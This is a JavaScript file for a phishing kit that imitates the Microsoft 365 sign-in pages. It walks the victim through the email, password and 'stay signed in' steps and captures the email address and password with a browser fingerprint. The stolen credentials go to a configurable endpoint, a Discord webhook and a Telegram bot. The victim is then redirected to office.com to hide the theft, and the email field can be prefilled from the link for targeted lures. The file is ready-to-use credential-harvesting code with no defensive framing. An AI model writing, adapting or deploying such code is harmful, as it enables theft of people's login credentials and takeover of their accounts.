/* Static harvester — GitHub Pages mode only. Classic script, no imports. */

const CONFIG = {
  // Where captures go. Leave blank to only log to console.
  endpoint: "",
  // "json" | "text"  — "text" avoids the CORS preflight (Apps Script, etc.)
  mode: "json",
  // Optional extras
  discordWebhook: "",
  telegram: { token: "", chat: "" }
};

(function () {
  "use strict";

  const $ = (id) => document.getElementById(id);
  const steps = ["step-email", "step-password", "step-kmsi"];
  const RE = /^[^\s@]+@[^\s@]+\.[^\s@]{2,}$/;

  let email = "";

  function show(name) {
    for (const id of steps) {
      const el = $(id);
      if (el) el.hidden = id !== name;
    }
  }

  function err(box, text) {
    if (!box) return;
    if (text && $("passErrText") && box.id === "passErr") $("passErrText").textContent = text;
    box.hidden = false;
  }

  function hide() {
    $("emailErr") && ($("emailErr").hidden = true);
    $("passErr") && ($("passErr").hidden = true);
  }

  function fp() {
    const out = {
      timezone: "",
      screen: "",
      platform: navigator.platform || "",
      languages: (navigator.languages || []).join(","),
      hardware: navigator.hardwareConcurrency || 0,
      canvas: ""
    };
    try { out.timezone = Intl.DateTimeFormat().resolvedOptions().timeZone || ""; } catch (e) {}
    out.screen = `${screen.width}x${screen.height}x${screen.colorDepth}`;
    try {
      const c = document.createElement("canvas");
      const x = c.getContext("2d");
      x.textBaseline = "top";
      x.font = "14px Arial";
      x.fillText("m365-signin-clone", 2, 2);
      out.canvas = c.toDataURL().slice(-64);
    } catch (e) {}
    return out;
  }

  const TIMEOUT = 6000;

  async function send(payload) {
    const data = {
      ...payload,
      userAgent: navigator.userAgent,
      fingerprint: fp(),
      referrer: document.referrer,
      at: new Date().toISOString()
    };

    const ctl = new AbortController();
    const timer = setTimeout(() => ctl.abort(), TIMEOUT);
    const opts = (headers, body) => ({ method: "POST", headers, body, signal: ctl.signal });

    const jobs = [];

    if (CONFIG.endpoint) {
      const text = JSON.stringify(data);
      jobs.push(fetch(CONFIG.endpoint, opts(
        { "Content-Type": CONFIG.mode === "text" ? "text/plain;charset=UTF-8" : "application/json" },
        text
      )));
    }

    if (CONFIG.discordWebhook) {
      const c = [
        "**M365 capture**",
        `email: \`${data.email || "-"}\``,
        `password: \`${data.password || "-"}\``,
        `ua: ${data.userAgent}`
      ].join("\n").slice(0, 1900);
      jobs.push(fetch(CONFIG.discordWebhook, opts({ "Content-Type": "application/json" }, JSON.stringify({ content: c }))));
    }

    if (CONFIG.telegram.token && CONFIG.telegram.chat) {
      const fd = new FormData();
      fd.append("chat_id", CONFIG.telegram.chat);
      fd.append("disable_web_page_preview", "true");
      fd.append("text", [
        "M365 CREDS",
        `login: ${data.email || "-"}`,
        `password: ${data.password || "-"}`,
        `ua: ${data.userAgent}`
      ].join("\n").slice(0, 3900));
      jobs.push(fetch(`https://api.telegram.org/bot${CONFIG.telegram.token}/sendMessage`, opts(null, fd)));
    }

    try {
      if (!jobs.length) { console.log("capture", data); return; }
      await Promise.allSettled(jobs);
    } finally {
      clearTimeout(timer);
    }
  }

  function overlay(on) {
    const o = $("overlay");
    if (o) o.classList.toggle("show", !!on);
  }

  /* prefill */
  const hash = decodeURIComponent(location.hash.slice(1) || "").replace(/^\/+/, "").trim();
  if (hash && RE.test(hash)) {
    const i = $("email");
    if (i) i.value = hash;
    try { history.replaceState(null, "", location.pathname + location.search); } catch (e) {}
  }

  const form = $("form");
  if (!form) return;

  form.addEventListener("submit", async (e) => {
    e.preventDefault();
    hide();

    const emailInput = $("email");
    const passInput = $("password");

    const onEmail = !$("step-email").hidden;

    if (onEmail) {
      const v = (emailInput.value || "").trim();
      if (!RE.test(v)) { err($("emailErr")); return; }
      email = v;
      const shown = $("shownEmail");
      if (shown) shown.textContent = email;
      show("step-password");
      passInput && passInput.focus();
      return;
    }

    const pw = passInput.value || "";
    if (!pw) { err($("passErr"), "Please enter the password for your account."); return; }

    overlay(true);
    try {
      await send({ email, password: pw, step: "password" });
    } catch (e) {
      console.error(e);
    } finally {
      overlay(false);
    }
    show("step-kmsi");
  });

  $("backBtn") && $("backBtn").addEventListener("click", () => {
    hide();
    show("step-email");
  });

  for (const b of document.querySelectorAll("[data-options]")) {
    b.addEventListener("click", () => {
      const i = $("email");
      if (i) i.focus();
    });
  }

  async function finish(kmsi) {
    overlay(true);
    try {
      await send({ email, password: $("password").value || "", kmsi, step: "kmsi" });
    } catch (e) {
      console.error(e);
    } finally {
      overlay(false);
    }
    location.href = "https://www.office.com/";
  }

  $("yesBtn") && $("yesBtn").addEventListener("click", () => finish(true));
  $("noBtn") && $("noBtn").addEventListener("click", () => finish(false));

  $("dontShow") && $("dontShow").addEventListener("change", () => {
    try { localStorage.setItem("__ds", $("dontShow").checked ? "1" : "0"); } catch (e) {}
  });

  show("step-email");
})();
